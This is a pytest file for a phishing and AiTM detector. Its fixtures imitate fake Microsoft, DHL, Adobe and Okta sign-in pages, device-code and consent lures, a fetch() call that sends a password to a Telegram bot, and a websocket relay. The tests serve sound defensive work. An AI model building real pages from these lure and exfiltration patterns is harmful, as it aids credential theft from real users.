"""Fake sign-in pages, AiTM, device codes and consent, and honest pages that look like them."""

from __future__ import annotations

import base64

import pytest

from socbox.analyzers.page_content import PageContentAnalyzer
from socbox.brands import owned_by_brand
from socbox.config import load_config
from socbox.detectors import Evidence, aitm, oauth, phishing
from socbox.visit import Download, Request, Screen, Visit

CONFIG = load_config()
PASSWORD = CONFIG["interaction"]["password"]
SITE = "https://portal.old-bakery.com/"
LOGIN = "<input type=email name=email placeholder=Email><input type=password placeholder=Password>"
MS_CONFIG = (
    '<script>$Config={"urlPost":"/common/login","sFT":"x","sCtx":"y",'
    '"urlGetCredentialType":"https://%s/common/GetCredentialType"};</script>'
)
AUTHORIZE = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=1&"


def judge(*pages: str | tuple[str, str], new: str = "", **visit) -> list[Evidence]:
    """Return the evidence for a visit that showed *pages*, given as HTML or (address, HTML)."""
    screens = [
        Screen("", *(page if isinstance(page, tuple) else (SITE, page))[:1], "",
               page[1] if isinstance(page, tuple) else page)
        for page in pages
    ]
    visit.setdefault("url", screens[0].url)
    recording = Visit(screens=screens, **visit)
    facts = [PageContentAnalyzer().read(screen, recording, CONFIG) for screen in screens]
    for page in facts:
        page.new_domain = new
    found = [
        evidence for detector in (aitm, oauth, phishing)
        for evidence in detector.detect(recording, facts, CONFIG)
    ]
    return sorted(found, key=lambda evidence: not evidence.proof)


def answer(url: str, *cookies: str, kind: str = "document", body: str = "", **headers) -> Request:
    names = {name.replace("_", "-"): value for name, value in headers.items()}
    return Request("GET", url, kind, body, 200, names, list(cookies))


def verdict(found: list[Evidence]) -> tuple[str, bool] | None:
    return (found[0].type, found[0].proof) if found else None


@pytest.mark.parametrize("html, result", [
    (f"<title>Agreement.pdf</title><p>Sign in with your email provider to view the document</p>"
     f"{LOGIN}", ("phishing", True)),
    (f"<title>Portal</title><p>Sign in with your email and password to view the document</p>"
     f"{LOGIN}", None),
    ("<title>DOCUMENT</title><p>To access shared document kindly choose your email provider</p>",
     ("phishing", False)),
    ("<title>DHL: customs fee</title><img alt=DHL><input name=cc placeholder='Card number'>",
     ("phishing", False)),
    ("<title>Bakery checkout</title><p>We ship with DHL</p><input autocomplete=cc-number>", None),
])
def test_mailbox_passwords_and_payment_cards(html, result) -> None:
    assert verdict(judge(html)) == result


# --- Fake sign-in pages ---------------------------------------------------------------

@pytest.mark.parametrize("html", [
    f"<title>Sign in</title><img alt='Microsoft logo'><h1>Sign in</h1>{LOGIN}",
    f"<title>DHL | Login</title><svg role=img aria-label=DHL></svg>{LOGIN}",
    f"<title>Shared document</title><img alt=Adobe><h2>Sign in to view the document</h2>{LOGIN}",
])
def test_a_page_that_shows_only_the_brand_is_fake(html) -> None:
    assert verdict(judge(html)) == ("phishing", True)


@pytest.mark.parametrize("html, host", [
    # The site names itself
    (f"<title>Ledgerly</title><img alt=Ledgerly><img alt=Microsoft><h1>Log in</h1>{LOGIN}", ""),
    (f"<title>Log in</title><h1>Log in</h1>{LOGIN}<div><img alt=Microsoft>Sign in with Microsoft"
     "</div>", ""),
    (f"<title>Log in</title>{LOGIN}<button><img alt=Google></button>", ""),
    (f"<title>Log in</title>{LOGIN}<a href='/auth/microsoft'><img alt=Microsoft></a>", ""),
    # A blog with its own login next to the article
    (f"<title>Reset a Microsoft password</title><img alt=Microsoft><h1>Tips</h1>{LOGIN}", ""),
    # Products on a company's own server
    (f"<title>Outlook Web App</title><img alt='Outlook Web App'>{LOGIN}", "mail.old-bakery.com"),
    (f"<title>Sign in - GitHub</title><img alt=GitHub>{LOGIN}", "github.old-bakery.com"),
    (f"<title>Sign in</title><img alt=SharePoint>{LOGIN}", "intranet.old-bakery.com"),
    # Its mailbox words are no warning
    (f"<title>Join</title><p>Email address Full name Password</p>{LOGIN}"
     "<input name=user value=jo@corp.com>", ""),
    (f"<title>Webmail</title><h1>Webmail</h1><p>Your session has expired.</p>{LOGIN}", ""),
])
def test_honest_sign_in_pages_are_no_proof(html, host) -> None:
    found = judge((f"https://{host}/" if host else SITE, html))
    assert not any(evidence.proof for evidence in found)


def test_a_sign_in_button_is_not_even_a_hint() -> None:
    page = f"<title>Log in</title><h1>Log in</h1>{LOGIN}"
    assert judge(page + "<button><img alt=Microsoft></button>") == []
    assert judge(page + "<button>Sign in with Microsoft</button>") == []


def test_brand_and_password_on_two_screens() -> None:
    first = "<title>Sign in</title><img alt=Microsoft><input type=email name=user>"
    second = "<title></title><p>Enter password</p><input type=password>"
    assert verdict(judge(first, second)) == ("phishing", True)
    # A help page about a brand, and then the site's own login
    article = "<title>Using Microsoft Teams</title>" + "<p>Our teams use it.</p>" * 100
    assert judge(article + "<input type=email name=newsletter>", second) == []


@pytest.mark.parametrize("receiver, result", [
    ("https://api.telegram.org/bot1/sendMessage", ("phishing", True)),
    ("https://collector.net/x", ("phishing", False)),
    ("https://old-bakery-api.net/login", None),
    ("https://old-bakery.eu.auth0.com/login", None),
    ("https://api.old-bakery.com/login", None),
])
def test_who_gets_the_password(receiver, result) -> None:
    sent = [answer(receiver, kind="fetch", body=f'{{"p":"{PASSWORD}"}}')]
    assert verdict(judge(f"<title>Log in</title>{LOGIN}", requests=sent)) == result


def test_a_chat_bot_in_a_contact_form_is_no_phishing() -> None:
    script = "<script>fetch('https://api.telegram.org/bot'+token+'/sendMessage')</script>"
    assert verdict(judge(f"<form>{LOGIN}</form>{script}")) == ("phishing", True)
    contact = "<form><textarea></textarea></form>"
    assert judge(f"<form>{LOGIN}</form>{contact}{script}") == []


def test_a_mailbox_warning() -> None:
    warning = "<title>Mail</title><p>Your mailbox is almost full. Sign in to keep it.</p>"
    assert verdict(judge(warning + LOGIN)) == ("phishing", False)
    filled = warning + "<input name=u value=jo@corp.com readonly><input type=password>"
    assert verdict(judge(filled)) == ("phishing", True)
    assert not any(e.proof for e in judge(("https://mail.corp.com/", filled)))


@pytest.mark.parametrize("encode", [
    lambda text: base64.b64encode(text.encode()).decode(), lambda text: text.encode().hex(),
])
def test_an_address_hidden_in_the_link(encode) -> None:
    html = "<title>Log in</title><input name=user value=jo@corp.com><input type=password>"
    assert verdict(judge(html, url=f"{SITE}#{encode('jo@corp.com')}")) == ("phishing", False)
    assert judge(html, url=f"{SITE}?email=jo%40corp.com") == []  # as in any invitation


# --- AiTM -------------------------------------------------------------------------------

def test_microsofts_server_under_a_foreign_name() -> None:
    page = "<title>Sign in to your account</title><input type=email name=loginfmt>"
    proxy = "https://login.harbor-dental.com/3f1c/oauth2/authorize"
    for reply in (
        answer(proxy, x_ms_ests_server="2.1"), answer(proxy, "ESTSAUTHPERSISTENT"),
        answer(proxy, "buid", "esctx-abc", "fpc"),
    ):
        assert verdict(judge((proxy, page), requests=[reply])) == ("aitm", True)
    # Azure storage has such headers as well, and Entra External ID runs on own addresses.
    for reply in (
        answer(proxy, x_ms_request_id="1"), answer(proxy, x_ms_ests_server="2", x_azure_ref="1"),
    ):
        assert judge((proxy, "<title>Sign in</title><input type=email>"), requests=[reply]) == []


def test_a_static_copy_is_phishing_and_a_rewritten_page_aitm() -> None:
    page = "<title>Sign in</title><input type=email name=loginfmt>"
    static = judge(MS_CONFIG % "login.microsoftonline.com" + page)
    assert verdict(static) == ("phishing", True)
    assert not any(evidence.type == "aitm" for evidence in static)
    assert verdict(judge(MS_CONFIG % "portal.old-bakery.com" + page)) == ("aitm", True)


def test_an_app_that_uses_msal_is_clean() -> None:
    page = (
        "<title>Ledgerly</title><script src='https://alcdn.msauth.net/browser/2.1/msal.js'></script>"
        "<script>const msal={auth:{authority:'https://login.microsoftonline.com/common'}}</script>"
        "<button>Sign in with Microsoft</button>"
    )
    assert judge(page) == []


def test_a_kit_with_a_live_connection() -> None:
    page = f"<title>Sign in</title><img alt=Microsoft>{LOGIN}"
    socket = [Request("GET", "wss://relay.example.net/s", "websocket")]
    assert verdict(judge(page, requests=socket)) == ("aitm", True)
    chat = f"<title>Ledgerly</title><h1>Log in</h1>{LOGIN}"
    assert judge(chat, requests=socket) == []


OKTA = (
    "<title>Old Bakery - Sign In</title><script>var oktaData={}</script><div id=okta-sign-in>"
    "<input name=identifier><input type=password></div>"
)


@pytest.mark.parametrize("host, title, new, result", [
    ("login.old-bakery.com", "Old Bakery", "", None),
    ("okta.old-bakery.com", "Okta", "", None),
    ("login.old-bakery.com", "Old Bakery", "registered 9 days ago", ("aitm", False)),
    ("sso.workspace-portal.com", "Old Bakery", "", ("aitm", False)),
    ("sso.workspace-portal.com", "Old Bakery", "registered 9 days ago", ("aitm", True)),
    ("bakery.okta-login.com", "Old Bakery", "", ("aitm", True)),
])
def test_okta_under_other_names(host, title, new, result) -> None:
    address = f"https://{host}/"
    reply = answer(address, x_okta_request_id="1")
    html = OKTA.replace("Old Bakery", title)
    assert verdict(judge((address, html), new=new, requests=[reply])) == result


# --- Device codes, consent and redirects ---------------------------------------------------

DEVICE = "<p>{}</p><b>{}</b><a href='https://microsoft.com/devicelogin'>Continue</a>"


@pytest.mark.parametrize("html, result", [
    (DEVICE.format("Your voicemail is ready. Enter the code.", "CSGRQPXL9"), ("device_code", True)),
    (DEVICE.format("Review the document", "".join(f"<i>{c}</i>" for c in "CSGRQPXL9")),
     ("device_code", True)),
    (DEVICE.format("Connect your TV", "WDJB-MJHT"), ("device_code", False)),
    (DEVICE.format("How to sign in on a TV", "CONTINUE"), None),
    (DEVICE.format("Sign in with the command line. Enter the code shown there.", ""), None),
    ("<p>Open your file share</p><pre>microsoft.com/devicelogin</pre><code>CSGRQPXL9</code>", None),
    (DEVICE.format("How attackers share a document. " * 100, "CSGRQPXL9"), None),
])
def test_device_codes(html, result) -> None:
    assert verdict(judge(html)) == result


def test_a_device_code_that_comes_after_the_lure() -> None:
    code = "<b>CSGRQPXL9</b><a href='https://microsoft.com/devicelogin'>Continue</a>"
    assert verdict(judge("<p>View your invoice</p>", code)) == ("device_code", True)


@pytest.mark.parametrize("query, result", [
    ("redirect_uri=https://reader-app.com/cb&scope=openid%20Mail.Read", ("consent", False)),
    ("redirect_uri=https://reader-app.com/cb&scope=https://graph.microsoft.com/Files.ReadWrite.All",
     ("consent", False)),
    ("redirect_uri=https://reader-app.com/cb&scope=openid%20profile%20offline_access", None),
    ("redirect_uri=https://www.office.com/&scope=Mail.Read", None),
    ("redirect_uri=http://[bad&scope=Mail.Read", None),
])
def test_consent_links(query, result) -> None:
    link = AUTHORIZE + query
    assert verdict(judge((link, "<title>Sign in to your account</title>"))) == result


def test_an_app_may_ask_for_mail_on_its_own_site() -> None:
    link = f"{AUTHORIZE}redirect_uri=https://api.reader-app.com/cb&scope=Mail.Read"
    page = f"<p>Connect your mailbox</p><a href='{link.replace('&', '&amp;')}'>Connect</a>"
    assert judge(("https://www.reader-app.com/", page)) == []
    assert verdict(judge(page)) == ("consent", False)


def test_a_sign_in_link_that_is_made_to_fail() -> None:
    hops = [
        answer(f"{AUTHORIZE}prompt=none&redirect_uri=https://files.example.net/d"),
        answer("https://files.example.net/d?error=interaction_required"),
    ]
    page = (hops[1].url, "<p>One moment</p>")
    assert verdict(judge(page, url=hops[0].url, hops=hops)) == ("phishing", False)
    file = [Download("a.zip", "https://files.example.net/a.zip")]
    assert verdict(judge(page, url=hops[0].url, hops=hops, downloads=file)) == ("malware", True)


def test_a_rented_server_does_not_belong_to_the_brand() -> None:
    assert owned_by_brand("portal.azure.com", CONFIG)
    assert not owned_by_brand("sign-in.westeurope.cloudapp.azure.com", CONFIG)
